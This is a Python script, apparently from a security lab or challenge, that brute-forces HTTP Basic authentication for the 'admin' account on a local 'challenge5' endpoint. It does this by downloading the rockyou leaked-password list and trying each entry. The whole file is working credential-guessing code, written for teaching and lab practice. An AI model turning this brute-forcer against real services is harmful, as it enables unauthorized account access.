#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This file implements the first bruteforce attack for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

from urllib.request import urlopen, Request, HTTPError
from base64 import b64encode
from gzip import decompress
from time import time
content = decompress(urlopen("https://github.com/zacheller/rockyou/raw/refs/heads/master/rockyou.txt.tar.gz").read())
start = time()
for password in content.splitlines():
    try:
        urlopen(Request("http://localhost:8080/challenge5", headers={"Authorization": "Basic " + b64encode(b"admin:" + password).decode()})).read()
    except HTTPError as e:
        continue
    else:
        print(password.decode())
        break
print(time() - start)